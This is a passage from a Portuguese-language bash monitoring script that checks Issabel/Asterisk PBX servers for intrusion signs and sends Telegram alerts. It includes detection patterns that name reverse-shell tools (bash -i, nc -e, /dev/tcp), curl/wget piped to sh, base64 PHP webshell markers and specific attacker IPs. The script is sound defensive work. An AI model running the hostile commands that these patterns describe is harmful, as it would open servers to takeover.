    grep -E '^(ExecStart|ExecStartPre|ExecStartPost)=' "$l" 2>/dev/null | cut -c1-140 | sed 's/^/        /'
  done
  find /tmp /var/tmp /dev/shm -type f \( -name '*.php' -o -name '*.sh' -o -perm -u+x \) 2>/dev/null | head -15 | while read -r l; do warn "arquivo suspeito em area temporaria: $l"; done

  sec "6. Binarios do sistema alterados"
  if command -v rpm >/dev/null 2>&1; then
    if [ "$mode" = "full" ]; then
      info "modo COMPLETO: verificando TODOS os pacotes (pode levar muitos minutos)..."
      timeout 3600 rpm -Va --noconfig 2>/dev/null | awk '$1 ~ /^..5/ && $2!="c" {print $NF}' | grep -E '^/(usr/)?(s?bin)/|^/usr/lib64?/' | head -40 | while read -r l; do warn "arquivo diferente do pacote original: $l"; done
    else
      # Rapido (segundos): compara o hash de cada ferramenta critica com o do pacote que a instalou
      local crit="ls ps ss netstat ifconfig ip lsof top pgrep pkill killall who w last lastlog id stat find grep sed bash login passwd su sudo ssh sshd scp crontab crond curl wget chattr lsattr systemctl service iptables rpm yum useradd userdel usermod md5sum sha256sum readlink dmesg lsmod" b f real line dg calc n=0 bad=0 seen=" "
      for b in $crit; do
        for f in /usr/bin/$b /usr/sbin/$b /bin/$b /sbin/$b; do
          [ -f "$f" ] || continue
          real="$(readlink -f "$f" 2>/dev/null)"; [ -f "$real" ] || continue
          case "$seen" in *" $real "*) continue ;; esac; seen="$seen$real "
          n=$((n+1))
          # CentOS 7: /bin e /sbin sao links para /usr/bin e /usr/sbin, mas varios pacotes (grep, sed, net-tools, rpm)
          # registram o caminho antigo (/bin/grep). Tenta todas as grafias antes de acusar "sem pacote".
          line=""; local cand
          for cand in "$f" "$real" "${real/#\/usr\/bin\//\/bin\/}" "${real/#\/usr\/sbin\//\/sbin\/}" "${real/#\/bin\//\/usr\/bin\/}" "${real/#\/sbin\//\/usr\/sbin\/}"; do
            line="$(rpm -q --dump -f "$cand" 2>/dev/null | awk -v p="$cand" '$1==p && $5 !~ /^012/{print; exit}')"   # ignora entrada de link simbolico (digest zerado); usa a do arquivo real
            [ -n "$line" ] && break
          done
          if [ -z "$line" ]; then warn "ferramenta critica SEM pacote de origem (pode ser trocada/plantada): $real"; bad=$((bad+1)); continue; fi
          dg="$(echo "$line" | awk '{print $4}')"
          case "${#dg}" in 32) calc="$(md5sum "$real" 2>/dev/null | awk '{print $1}')" ;; 64) calc="$(sha256sum "$real" 2>/dev/null | awk '{print $1}')" ;; *) continue ;; esac
          [ "$calc" = "$dg" ] || { warn "ferramenta critica DIFERENTE do pacote original (possivel binario trocado): $real"; bad=$((bad+1)); }
        done
      done
      info "${n} ferramentas criticas conferidas com o hash do pacote; ${bad} divergencia(s). (Todos os pacotes: ipbx-sentinel --audit ${days} full)"
    fi
  else info "rpm nao disponivel"; fi

  sec "7. Arquivos alterados nos ultimos ${days} dias (fora do esperado)"
  find /etc /usr/local /opt /root /var/spool/cron /var/lib/asterisk/agi-bin /var/www/cgi-bin -type f -mtime "-${days}" 2>/dev/null \
    | grep -vE 'ipbx-sentinel|ipbx-watchdog|/etc/ipbx/|\.bash_history|/etc/(mtab|resolv|adjtime|asterisk/.*(cdr|queues_log)|alternatives|ld.so.cache)|/root/ipbx-' | head -40 | sed 's/^/  /'

  sec "8. Origem do ataque (logs do Apache x arquivos em quarentena)"
  if [ -d "$QUAR_ROOT" ]; then
    local q; q="$(find "$QUAR_ROOT" -type f ! -name INDEX.tsv -printf '%TY-%Tm-%Td %TH:%TM\n' 2>/dev/null | sort)"
    [ -n "$q" ] && info "arquivos em quarentena: $(echo "$q" | wc -l) | data de modificacao mais antiga: $(echo "$q" | head -1) | mais recente: $(echo "$q" | tail -1)  (a mais antiga indica quando o invasor entrou, no maximo; o invasor pode falsificar datas - confira tambem a data dos arquivos em /opt/sipsentinel e do /var/log/cron)"
  fi
  local pats; pats="$(mktemp)"
  awk -F'\t' '{n=$2; sub(/.*\//,"",n); print n}' "$QUAR_ROOT"/INDEX.tsv 2>/dev/null | sort -u | grep -vxE 'index\.php|config\.php|ajax\.php|configs\.php|config\.all\.php' > "$pats"
  if [ -s "$pats" ]; then
    local logs; logs="$(ls /var/log/httpd/*access_log* /var/log/apache2/*access* 2>/dev/null)"
    info "arquivos maliciosos distintos conhecidos: $(wc -l < "$pats")"
    for f in $logs; do case "$f" in *.gz) zcat "$f" 2>/dev/null;; *) cat "$f" 2>/dev/null;; esac; done | grep -F -f "$pats" | awk '{print $1}' | sort | uniq -c | sort -rn | head -10 | sed 's/^/     acessos aos arquivos maliciosos, por IP: /'
  else info "sem itens em quarentena para cruzar"; fi
  rm -f "$pats"

  sec "9. Asterisk (acessos externos e desvios)"
  awk '/^\[/{sec=$0} /^(permit|deny)/{print sec" "$0}' /etc/asterisk/manager.conf 2>/dev/null | grep -E 'permit *= *0\.0\.0\.0' | while read -r l; do warn "AMI aberto para qualquer origem: $l"; done
  grep -hiE '^ *bindaddr *= *0\.0\.0\.0' /etc/asterisk/manager.conf 2>/dev/null | head -1 | while read -r l; do warn "AMI escutando em todas as interfaces ($l): restrinja a 127.0.0.1 ou ao firewall"; done
  awk '/^\[/{sec=$0} /^(permit|deny)/{print sec" "$0}' /etc/asterisk/manager*.conf 2>/dev/null | grep -vE '^\[general\]' | grep -E 'permit *= *(0\.0\.0\.0|[0-9.]+/0\.0\.0\.0)' | head -5 | while read -r l; do warn "usuario AMI aceita qualquer origem: $l"; done
  grep -hiE '^ *allowguest *= *yes' /etc/asterisk/sip*.conf 2>/dev/null | head -1 | while read -r l; do warn "SIP aceita chamadas de visitante sem autenticacao ($l)"; done
  info "secao 9 verifica: AMI aberto, bindaddr 0.0.0.0, allowguest; dialplan malicioso e checado a cada minuto pelo monitor do host"
  grep -nE 'thanku-outcall|custom-get-extensions|Dial\(.*[0-9]{11,}' /etc/asterisk/extensions*.conf 2>/dev/null | head -5 | while read -r l; do warn "dialplan suspeito: $l"; done
  grep -nEi '^\[injection-[0-9]+\]|PD9waHA|eval *\(' /etc/asterisk/extensions*.conf 2>/dev/null | cut -c1-160 | head -5 | while read -r l; do warn "injecao no dialplan: $l"; done

  sec "RESUMO"
  if [ "$AF" -eq 0 ]; then echo "  Nenhum sinal de alerta encontrado nesta auditoria."; else echo "  ${AF} ponto(s) marcado(s) com [!] para voce revisar."; fi
  echo "  Esta auditoria so le o servidor. Reinstalar a partir de backup limpo continua sendo o caminho mais seguro apos um RCE."
  } 2>&1 | tee "$out"
  echo; echo "Relatorio salvo em: $out"
}

report_identity() {
  [ "${#IDENT_CHANGES[@]}" -gt 0 ] || return 0
  local msg c i=0
  msg="ALERTA DE CONTAS"$'\n'"Mudancas em usuarios/senhas desde a ultima verificacao:"$'\n'
  for c in "${IDENT_CHANGES[@]}"; do i=$((i+1)); [ $i -gt 12 ] && { msg+=$'\n'"... e mais $(( ${#IDENT_CHANGES[@]} - 12 ))"; break; }; msg+=$'\n'"- ${c}"; log "CONTAS: ${c}"; done
  msg+=$'\n\n'"Se voce NAO fez essa mudanca: troque as senhas agora, revise acessos recentes e rode ipbx-sentinel --scan."
  send_telegram "$msg"
}

report() {
  [ "${#FOUND[@]}" -gt 0 ] || return 0
  local msg line
  msg="ALERTA DE SEGURANCA"$'\n'
  [ "$SENTINEL_ACTION" = "quarantine" ] && msg+="Acao: item(ns) movido(s) para quarentena (reversivel)."$'\n' || msg+="Acao: apenas alerta (nada foi movido)."$'\n'
  local i=0
  for line in "${FOUND[@]}"; do
    i=$((i+1)); [ $i -gt 10 ] && { msg+="... e mais $(( ${#FOUND[@]} - 10 )) item(ns)."$'\n'; break; }
    IFS='|' read -r why f dest ips <<<"$line"
    msg+=$'\n'"- ${f}"$'\n'"  motivo: ${why}"
    [ -n "$ips" ] && msg+=$'\n'"  origem provavel: ${ips}"
  done
  msg+=$'\n\n'"Para ver/restaurar: ipbx-sentinel --list | --restore ARQUIVO"
  send_telegram "$msg"
}

# ------------------------------------------------------------------------------
# CHECKS DE HOST (herdados do antigo monitor_prisma.sh). Leves, rodam a cada minuto.
# ------------------------------------------------------------------------------
seen_once() {  # $1 = chave; devolve 0 so na primeira vez (evita alerta repetido a cada minuto)
  [ "${DIGEST_MODE:-0}" = "1" ] && return 0   # resumo: tudo que esta ativo conta, sem gravar o historico
  mkdir -p "$STATE_DIR" 2>/dev/null; chmod 700 "$STATE_DIR" 2>/dev/null
  local h; h="$(printf '%s' "$1" | sha256sum | awk '{print $1}')"
  grep -qxF "$h" "$STATE_DIR/host.seen" 2>/dev/null && return 1
  echo "$h" >> "$STATE_DIR/host.seen"; chmod 600 "$STATE_DIR/host.seen" 2>/dev/null
  return 0
}

seen_forget() {  # $1 = chave: esquece o alerta (a condicao sumiu; se voltar, avisa de novo)
  [ "${DIGEST_MODE:-0}" = "1" ] && return 0
  local h; h="$(printf '%s' "$1" | sha256sum | awk '{print $1}')"
  [ -f "$STATE_DIR/host.seen" ] && { grep -vxF "$h" "$STATE_DIR/host.seen" > "$STATE_DIR/host.seen.tmp" 2>/dev/null; mv -f "$STATE_DIR/host.seen.tmp" "$STATE_DIR/host.seen" 2>/dev/null; }
  return 0
}

# Lembrete diario: o alerta de queda (firewall/fail2ban) so saia uma vez e podia passar despercebido (v5-Prisma ficou 6 semanas
# sem firewall). Enquanto continuar parado, repete no maximo 1 vez por dia (o arquivo-flag guarda desde quando).
# Diz (em texto) por que o firewall esta sem protecao; vazio = protegido.
fw_probe() {
  local svc="$1" st rules n
  st="$(systemctl is-active "$svc" 2>/dev/null)"; [ -n "$st" ] || st=inactive
  if [ "$svc" = "iptables" ]; then
    # Nao deu para ler as regras (comando ausente ou com erro): resultado DESCONHECIDO, nunca alerta (evita falso alarme).
    local out
    if ! command -v iptables >/dev/null 2>&1 || ! out="$(iptables -S 2>/dev/null)" || [ -z "$out" ]; then
      seen_once "fwunk|$HOSTNAME_S" && log "FIREWALL: nao foi possivel ler as regras do iptables (comando ausente ou sem resposta): nada a avisar."
      return 0
    fi
    n="$(printf '%s\n' "$out" | grep -c .)"
    if [ "$st" != "active" ]; then
      if [ "${n:-0}" -ge "${SENTINEL_FW_MINRULES:-30}" ] && printf '%s\n' "$out" | grep -q -- '-A INPUT'; then
        seen_once "fwsvc|$HOSTNAME_S" && log "FIREWALL: servico iptables parado, mas as regras da central estao carregadas (${n} regras): protegido."
        return 0
      fi
      echo "parado (estado: ${st}) e sem regras carregadas"; return 0
    fi
    rules="$n"
    [ "${rules:-0}" -lt 5 ] && echo "ativo, mas praticamente SEM REGRAS (${rules} linhas): o servidor esta aberto"
    return 0
  fi
  [ "$st" = "active" ] || echo "parado (estado: ${st})"
  return 0
}

flag_due() { [ -f "$1" ] && [ -n "$(find "$1" -mmin +"${SENTINEL_REMIND_MIN:-1440}" 2>/dev/null)" ]; }

# Logo apos ligar/reiniciar a central os servicos sobem aos poucos: nao e protecao caida. Carencia (padrao 10 min).
recem_ligado() {
  local up; up="$(cut -d. -f1 /proc/uptime 2>/dev/null)"
  [ -n "$up" ] && [ "$up" -lt "${SENTINEL_BOOT_GRACE:-600}" ]
}

check_firewall() {
  command -v systemctl >/dev/null 2>&1 || return 0
  local svc="" st rules bad=0 flag="$STATE_DIR/fw.down"
  mkdir -p "$STATE_DIR" 2>/dev/null
  if systemctl is-enabled iptables >/dev/null 2>&1 || systemctl is-active iptables >/dev/null 2>&1; then svc=iptables
  elif systemctl is-enabled firewalld >/dev/null 2>&1 || systemctl is-active firewalld >/dev/null 2>&1; then svc=firewalld; fi
  [ -n "$svc" ] || return 0
  recem_ligado && return 0
  # O que importa e ter REGRAS carregadas, nao o estado do servico: na central o firewall pode estar no ar com o servico "iptables"
  # parado (as regras vem do modulo de seguranca da central). So alerta quando de fato nao ha protecao.
  local why; why="$(fw_probe "$svc")"
  [ -n "$why" ] && bad=1
  # Confirmacao: reload do fail2ban/iptables (ex.: atualizacao) deixa as regras vazias por instantes. Reconfere antes de alertar.
  if [ "$bad" = "1" ] && [ ! -f "$flag" ] && [ "${SENTINEL_FW_RECHECK:-8}" -gt 0 ]; then
    sleep "${SENTINEL_FW_RECHECK:-8}"
    why="$(fw_probe "$svc")"; bad=0; [ -n "$why" ] && bad=1
  fi
  if [ "$bad" = "1" ]; then
    if flag_due "$flag"; then
      local desde; desde="$(head -n 1 "$flag" 2>/dev/null)"; touch "$flag"
      log "FIREWALL: LEMBRETE ${svc} ${why} (desde ${desde:-data desconhecida})."
      send_telegram "LEMBRETE: FIREWALL CONTINUA SEM PROTECAO"$'\n'"Servico: ${svc} - ${why}"$'\n'"Desde: ${desde:-data desconhecida}. Este aviso se repete 1 vez por dia ate o firewall voltar."
    fi
    if [ ! -f "$flag" ]; then
      date '+%d/%m/%Y %H:%M' > "$flag"
      log "FIREWALL: ${svc} ${why}."
      send_telegram "ALERTA: FIREWALL SEM PROTECAO"$'\n'"Servico: ${svc} - ${why}"$'\n'"Acao: $([ "$SENTINEL_FIREWALL_HEAL" = "1" ] && echo "reativando o firewall." || echo "apenas alerta.")"
    fi
    [ "$SENTINEL_FIREWALL_HEAL" = "1" ] && systemctl restart "$svc" >/dev/null 2>&1
  elif [ -f "$flag" ]; then
    rm -f "$flag"; log "FIREWALL: ${svc} restabelecido."
    send_telegram "Firewall restabelecido"
  fi
}

# Padrao IPbx: todo Issabel (Rocky Linux 8) tem iptables + fail2ban ativos. So alerta (uma vez por queda).
check_fail2ban() {
  command -v systemctl >/dev/null 2>&1 || return 0
  recem_ligado && return 0
  local flag="$STATE_DIR/f2b.down" st why=""
  mkdir -p "$STATE_DIR" 2>/dev/null
  if ! systemctl list-unit-files 2>/dev/null | grep -q '^fail2ban\.service'; then why="nao instalado"
  else st="$(systemctl is-active fail2ban 2>/dev/null)"; [ "$st" = "active" ] || why="parado (estado: ${st:-inactive})"; fi
  if [ -n "$why" ]; then
    if flag_due "$flag"; then
      local desde; desde="$(head -n 1 "$flag" 2>/dev/null)"; touch "$flag"
      log "FAIL2BAN: LEMBRETE ${why} (desde ${desde:-data desconhecida})."
      send_telegram "LEMBRETE: FAIL2BAN CONTINUA SEM PROTECAO"$'\n'"Servico: fail2ban - ${why}"$'\n'"Desde: ${desde:-data desconhecida}. Este aviso se repete 1 vez por dia ate o fail2ban voltar."
    fi
    if [ ! -f "$flag" ]; then
      date '+%d/%m/%Y %H:%M' > "$flag"; log "FAIL2BAN: ${why}."
      send_telegram "ALERTA: FAIL2BAN SEM PROTECAO"$'\n'"Servico: fail2ban - ${why}"$'\n'"Efeito: tentativas de senha (SIP/SSH/painel) nao sao bloqueadas."$'\n'"Acao: apenas alerta."
    fi
  elif [ -f "$flag" ]; then
    rm -f "$flag"; log "FAIL2BAN: restabelecido."; send_telegram "Fail2ban restabelecido"
  fi
}

check_dialplan() {
  local g="${SENTINEL_DIALPLAN_GLOB:-/etc/asterisk/extensions*.conf}" hit
  # shellcheck disable=SC2086
  hit="$(grep -nE 'thanku-outcall|custom-get-extensions' $g 2>/dev/null | head -n 2)"
  [ -n "$hit" ] || return 0
  seen_once "dialplan|$hit" || return 0
  log "DIALPLAN malicioso: $hit"
  send_telegram "ALERTA: DIALPLAN MALICIOSO"$'\n'"Rotas piratas (thanku-outcall) encontradas no Asterisk:"$'\n'"${hit}"$'\n\n'"Nada foi alterado. Rode ipbx-security para limpar."
}

# Injecao de dialplan (incidente Couro Nobre, 02/11/2026): regra criada no modulo de injecoes do PBX vira
# o contexto [injection-N] em extensions_additional.conf, intercepta um ramal (a chamada cai com 603) e carrega
# payload de webshell em Base64 (PD9waHA... = "<?php"). So alerta; a remocao e feita pelo tecnico no painel.
check_dialplan_injection() {
  local g="${SENTINEL_DIALPLAN_GLOB:-/etc/asterisk/extensions*.conf}" hit
  # shellcheck disable=SC2086
  hit="$(grep -nEi '^\[injection-[0-9]+\]|PD9waHA|<\?php|eval *\(|base64 *(-d|--decode)|(System|Shell)\(.*(curl|wget|base64|bash -i|nc -e|/dev/tcp|>[^)]*\.php)' $g 2>/dev/null | cut -c1-160 | head -n 3)"
  [ -n "$hit" ] || return 0
  seen_once "dialplan-inj|$hit" || return 0
  log "DIALPLAN injecao: $hit"
  send_telegram "ALERTA: INJECAO NO DIALPLAN"$'\n'"Regra suspeita no Asterisk (pode desviar ramais e criar webshell PHP):"$'\n'"${hit}"$'\n\n'"Nada foi alterado. Remova a regra em Injecoes do PBX, recarregue o dialplan e rode: ipbx-sentinel --scan"$'\n'"Se a falha do framework estiver pendente: ipbx-sentinel --update-framework."
}

cron_of() {  # $1 = usuario
  if [ -n "${SENTINEL_CRON_DIR:-}" ]; then cat "$SENTINEL_CRON_DIR/$1" 2>/dev/null; else crontab -l -u "$1" 2>/dev/null; fi
}

check_cron() {
  local a r msg=""
  a="$(cron_of asterisk | grep -v '^#' | grep -E 'php|sh|wget|curl|cache|supportpbx|emad' | head -n 1)"
  r="$(cron_of root | grep -v '^#' | grep -E 'postroot|212\.83\.160|curl.*http|wget.*http|python.*http' | head -n 1)"
  [ -n "$a$r" ] || return 0
  seen_once "cron|$a|$r" || return 0
  [ -n "$a" ] && msg+=$'\n'"usuario asterisk: ${a}"
  [ -n "$r" ] && msg+=$'\n'"usuario root: ${r}"
  log "CRON suspeito:${msg//$'\n'/ | }"
  send_telegram "ALERTA: CRONTAB SUSPEITO${msg}"$'\n\n'"Nada foi alterado. Revise com: crontab -l -u asterisk"
}

# Aviso oficial Issabel (02/08/2026): issabel-framework <= 4.0.0-12 (Issabel 4) ou <= 5.0.0-3
# (Issabel 5) permite controle remoto. Detecta a versao e o repositorio de correcao certo.
FW_VER=""; FW_FIX_REPO=""
framework_vulnerable() {  # 0 = vulneravel (preenche FW_VER e FW_FIX_REPO)
  local v="${SENTINEL_FRAMEWORK_VER:-}" ver rel major lim_rel vuln=0
  if [ -z "$v" ]; then
    command -v rpm >/dev/null 2>&1 || return 1
    v="$(rpm -q --qf '%{VERSION}-%{RELEASE}' issabel-framework 2>/dev/null)" || return 1
  fi
  case "$v" in [0-9]*-*) ;; *) return 1 ;; esac
  ver="${v%%-*}"; rel="${v#*-}"; rel="${rel%%[!0-9]*}"; rel="${rel:-0}"; major="${ver%%.*}"
  case "$major" in
    4) lim_rel=12; FW_FIX_REPO=issabel-updates ;;
    5) lim_rel=3;  FW_FIX_REPO=issabel-cinco-updates ;;
    *) return 1 ;;
  esac
  if [ "$ver" = "$major.0.0" ]; then [ "$rel" -le "$lim_rel" ] && vuln=1
  elif [ "$(printf '%s\n%s\n' "$ver" "$major.0.0" | sort -V | head -1)" = "$ver" ]; then vuln=1; fi
  FW_VER="$v"; [ "$vuln" = "1" ]
}

check_framework() {  # so alerta (cron de 1 min); a correcao e feita por --update-framework
  framework_vulnerable || return 0
  seen_once "framework|$FW_VER" || return 0
  log "FRAMEWORK vulneravel: issabel-framework ${FW_VER}"
  send_telegram "ALERTA: ATUALIZACAO DE SEGURANCA PENDENTE"$'\n'"issabel-framework ${FW_VER} tem falha critica (aviso oficial de 02/08/2026) que permite controle remoto do servidor."$'\n\n'"Corrija com: ipbx-sentinel --update-framework (faz snapshot antes)."$'\n'"A atualizacao NAO remove malware ja instalado: rode ipbx-sentinel --scan."
}

snapshot_pre_update() {  # $1 = descricao (regra de snapshot pre-atualizacao)
  local ts dir root="${SENTINEL_BACKUP_ROOT:-/var/backup/ipbx}" f
  ts="$(date '+%Y-%m-%d_%H%M%S')"; dir="$root/backup_${ts}"
  mkdir -p "$dir/html" "$dir/db" "$dir/asterisk" 2>/dev/null || return 1
  echo "$1 - $(date '+%d/%m/%Y as %H:%M:%S')" > "$dir/manifesto.txt"
  for f in /var/www/db/menu.db /var/www/db/acl.db; do [ -f "$f" ] && cp -pf "$f" "$dir/db/" 2>/dev/null; done
  for f in extensions_custom.conf extensions_override_issabelpbx.conf features_general_custom.conf pjsip.conf pjsip_custom.conf; do [ -f "/etc/asterisk/$f" ] && cp -pf "/etc/asterisk/$f" "$dir/asterisk/" 2>/dev/null; done
  crontab -l > "$dir/crontab.txt" 2>/dev/null
  rpm -qa 2>/dev/null | grep -i issabel | sort > "$dir/pacotes-issabel.txt"
  ln -sfn "$dir" "$root/latest" 2>/dev/null
  echo "$dir"
}

cmd_update_framework() {
  framework_vulnerable || { echo "issabel-framework ${FW_VER:-nao encontrado}: nada a corrigir."; return 0; }
  local pm snap rc old="$FW_VER"
  pm="$(command -v yum || command -v dnf)"; [ -n "$pm" ] || { echo "yum/dnf nao encontrado."; return 1; }
  snap="$(snapshot_pre_update "Atualizacao de seguranca issabel-framework ${old} (aviso oficial 02/08/2026)")" || { echo "Snapshot falhou; atualizacao cancelada."; return 1; }
  echo "Snapshot gravado em: $snap"
  echo "Atualizando issabel-framework ($old) pelo repositorio ${FW_FIX_REPO}..."
  timeout 900 "$pm" -y --disablerepo='*' --enablerepo="$FW_FIX_REPO" update issabel-framework >> "$LOG_FILE" 2>&1; rc=$?
  SENTINEL_FRAMEWORK_VER=""
  if [ $rc -eq 0 ] && ! framework_vulnerable; then
    local nv; nv="$(rpm -q --qf '%{VERSION}-%{RELEASE}' issabel-framework 2>/dev/null)"
    log "FRAMEWORK atualizado: ${old} -> ${nv}"
    send_telegram "issabel-framework atualizado com sucesso em ${HOSTNAME_S}: ${old} -> ${nv} ($(date '+%d/%m/%Y %H:%M:%S')). Snapshot: ${snap}. A atualizacao nao remove malware antigo: rode ipbx-sentinel --scan."
    echo "OK: ${old} -> ${nv}"
  else
    log "FRAMEWORK: falha ao atualizar (codigo ${rc}); ver ${LOG_FILE}"
    send_telegram "FALHA ao atualizar issabel-framework em ${HOSTNAME_S} (versao ${old}). Rode manualmente: ${pm} --disablerepo=* --enablerepo=${FW_FIX_REPO} update issabel-framework. Snapshot: ${snap}"
    echo "FALHA ao atualizar (codigo $rc). Detalhes em ${LOG_FILE}"; return 1
  fi
}

# Persistencia de invasor com poderes de root (caso real Issabel 4): conta UID 0 extra,
# rc.local baixando e executando script remoto (postroot.sh) e sudo sem senha para tudo.
# So ALERTA, uma vez por achado; nunca altera nada.
persist_alert() {  # $1 = chave de deduplicacao, $2 = mensagem
  seen_once "persist|$1" || return 0
  log "PERSISTENCIA: $2"
  send_telegram "ALERTA: PERSISTENCIA DE INVASOR"$'\n'"$2"$'\n\n'"Nada foi alterado. Rode: ipbx-sentinel --audit  (com root comprometido, o caminho mais seguro e reinstalar a partir de backup limpo)."
}

check_persistence() {
  local u l f cur known="$STATE_DIR/uid0.known"
  cur="$(awk -F: '$3==0 && $1!="root"{print $1}' "${SENTINEL_PASSWD:-/etc/passwd}" 2>/dev/null)"
  # Conta UID 0 que foi apagada e voltou (o invasor recria) tem de alertar de novo: esquece as que sumiram.
  if [ -f "$known" ]; then
    while read -r u; do [ -n "$u" ] && ! printf '%s\n' "$cur" | grep -qxF "$u" && seen_forget "persist|uid0|$u"; done < "$known"
  fi
  mkdir -p "$STATE_DIR" 2>/dev/null; printf '%s\n' "$cur" | sed '/^$/d' > "$known" 2>/dev/null
  while read -r u; do [ -n "$u" ] && persist_alert "uid0|$u" "usuario com poderes de root alem do root: $u (UID 0)"; done <<< "$cur"
  for f in ${SENTINEL_RCLOCAL:-/etc/rc.local /etc/rc.d/rc.local}; do
    [ -r "$f" ] || continue
    while read -r l; do [ -n "$l" ] && persist_alert "rc|$f|$l" "$f baixa e executa script remoto a cada boot: $l"; done \
      < <(grep -vE '^\s*#' "$f" 2>/dev/null | grep -E '(curl|wget)[^|]*\|[^|]*(ba)?sh|postroot|212\.83\.160|104\.194\.143')
  done
  # shellcheck disable=SC2086
  while read -r l; do [ -n "$l" ] && persist_alert "sudo|$l" "sudo SEM SENHA para qualquer comando: $l"; done \
    < <(cat ${SENTINEL_SUDOERS:-/etc/sudoers /etc/sudoers.d/*} 2>/dev/null | grep -vE '^\s*#' | grep -E 'NOPASSWD:\s*ALL\s*$' \
        | awk -v ok=",root,${SENTINEL_SUDO_OK// /}," '{u=$1; if (index(ok, "," u ",")==0) print}')
}

# Atributo imutavel/append-only em arquivos criticos: truque de invasor para impedir a
# remocao de contas e persistencias (chattr +i /etc/passwd). So alerta.
check_immutable() {
  command -v lsattr >/dev/null 2>&1 || return 0
  local f a
  for f in ${SENTINEL_ATTR_FILES:-/etc/passwd /etc/shadow /etc/group /etc/gshadow /etc/sudoers /etc/rc.local /etc/rc.d/rc.local /etc/crontab /etc/ld.so.preload /var/spool/cron/root /var/spool/cron/asterisk}; do
    [ -e "$f" ] || continue
    a="$(lsattr -d "$f" 2>/dev/null | awk '{print $1}')"
    case "$a" in
      *i*|*a*) persist_alert "attr|$f|$a" "arquivo critico PROTEGIDO contra alteracao (atributo ${a}), truque de invasor para impedir a remocao de contas/persistencias: $f  (para remover: chattr -i -a $f)" ;;
    esac
  done
}

# Agente de botnet de ataque SIP (caso real: "SIP Sentinel" em /opt/sipsentinel, usa SIPVicious/svmap
# para varrer redes de terceiros e tentar chamadas fraudulentas). So alerta, uma vez por achado.
check_botnet() {
  local d p
  for d in ${SENTINEL_BOTNET_DIRS:-/opt/sipsentinel /etc/sipsentinel /tmp/.sipvicious-home}; do
    [ -e "$d" ] && persist_alert "botnet|dir|$d" "pasta de ferramenta de ataque SIP encontrada: $d (agente que varre redes de terceiros e tenta chamadas fraudulentas)"
  done
  p="$(pgrep -af 'sipsentinel/agent\.py|svmap|svwar|svcrack|sipvicious' 2>/dev/null | grep -v 'pgrep' | head -1)"
  [ -n "$p" ] && persist_alert "botnet|proc" "processo de varredura/ataque SIP em execucao neste servidor: $(echo "$p" | cut -c1-120)"
}

# Logs de acesso atuais do Apache. Inclui o log por dominio (ex.: cliente.dominio_access.log), que e onde o Issabel
# com virtualhost grava; ignora os rotacionados (-AAAAMMDD, .1, .gz) para nao alertar sobre eventos antigos.
access_logs() {
  local l
  for l in ${SENTINEL_ACCESS_LOGS:-/var/log/httpd/*access* /var/log/apache2/access.log}; do
    [ -f "$l" ] || continue
    case "${l##*/}" in *.gz|*.xz|*.bz2|*-[0-9]*|*.[0-9]) continue ;; esac
    printf '%s\n' "$l"
  done
}

# Invasao pela API REST do PBX (incidente Couro Nobre, 26/11/2026): quem tem a senha do admin chama /pbxapi/ de fora,
# cria regra de dialplan (/pbxapi/dialplaninjection) ou manda o Asterisk executar comando (/pbxapi/manager/originate com
# System). Alerta quando um IP de FORA recebe resposta 2xx nesses caminhos (com o bloqueio do instalador, de fora vem 403).
check_pbxapi_abuse() {
  [ "${DIGEST_MODE:-0}" = "1" ] && return 0
  local l hit ip ep code n=0
  for l in $(access_logs); do
    while read -r hit; do
      [ -n "$hit" ] || continue
      ip="${hit%% *}"
      case "$ip" in 127.0.0.1|::1|::ffff:127.0.0.1) continue ;; esac
      ep="$(printf '%s' "$hit" | sed -E 's/.*"[A-Z]+ (\/pbxapi\/[A-Za-z_]+(\/[A-Za-z_]+)?)[^ ]* HTTP.*/\1/')"
      code="$(printf '%s' "$hit" | sed -E 's/.*" ([0-9]{3}) .*/\1/')"
      if [ "$ep" = "/pbxapi/authenticate" ] && [ -e "${SENTINEL_PBXAPI_OPEN:-/etc/ipbx/pbxapi-externo.liberado}" ]; then continue; fi  # cliente liberou a API por fora de proposito
      seen_once "pbxapi|$ip|$ep" || continue
      n=$((n+1)); [ "$n" -le 3 ] || continue
      log "PBXAPI abuso: $ip $ep ($code)"
      if [ "$ep" = "/pbxapi/authenticate" ]; then send_telegram "ALERTA: LOGIN NA API DO PBX VINDO DE FORA"$'\n'"O IP $ip entrou na API da central (resposta $code) com a senha de admin. Nos dois ataques de nov/2026 esse foi o primeiro passo. Troque a senha do admin e confira o servidor (ipbx-sentinel --audit)."$'\n'"$(printf '%s' "$hit" | cut -c1-200)"; continue; fi
      send_telegram "ALERTA: INVASAO PELA API DO PBX"$'\n'"O IP $ip chamou $ep com sucesso (resposta $code). Esse caminho cria regras no dialplan ou executa comandos no servidor."$'\n'"$(printf '%s' "$hit" | cut -c1-200)"$'\n\n'"Troque AGORA a senha do admin do PBX e as demais senhas, remova regras em Injecoes do PBX e rode: ipbx-sentinel --scan. Confira o bloqueio: /etc/httpd/conf.d/ipbx-pbxapi.conf"
    done < <(tail -n 5000 "$l" 2>/dev/null | grep -aE '"[A-Z]+ /pbxapi/(manager|dialplaninjection|authenticate)[^ ]* HTTP/[0-9.]+" 20[0-9] ')
  done
}

# Tira o arquivo perigoso da pasta web (move para a quarentena, reversivel com --restore) sem novo alerta.
# Assim ele deixa de aparecer no resumo diario. Respeita SENTINEL_ACTION=alert (nao move).
quarantine_quiet() {  # $1 = caminho, $2 = motivo
  local f="$1" why="$2" dest
  [ "$SENTINEL_ACTION" = "quarantine" ] || return 0
  [ -f "$f" ] || return 0
  is_allowed "$f" && return 0
  [ -n "$QUAR_DIR" ] || { QUAR_DIR="$QUAR_ROOT/$(date '+%Y-%m-%d_%H%M%S')"; mkdir -p "$QUAR_DIR" && chmod 700 "$QUAR_ROOT" "$QUAR_DIR" 2>/dev/null; }
  dest="$QUAR_DIR/${f#/}"
  mkdir -p "$(dirname "$dest")" && mv -f "$f" "$dest" 2>/dev/null || return 0
  chmod 000 "$dest" 2>/dev/null
  printf '%s\t%s\t%s\t%s\n' "$(date '+%F %T')" "$f" "$dest" "$why" >> "$QUAR_ROOT/INDEX.tsv" 2>/dev/null
  log "ARQUIVO movido para a quarentena [$why]: $f -> $dest"
}

# Arquivo de dump com segredos na pasta web (o invasor grava senhas ali e baixa de fora: zt9loot.txt, drop_*.txt).
# Reconhece pelo conteudo (nomes de senha do sistema) ou pelo nome; ja TRANCA o acesso (chmod 000) para parar o vazamento.
check_web_dumps() {
  [ -d "$WEB_DIR" ] || return 0
  local f
  while read -r f; do
    [ -n "$f" ] || continue
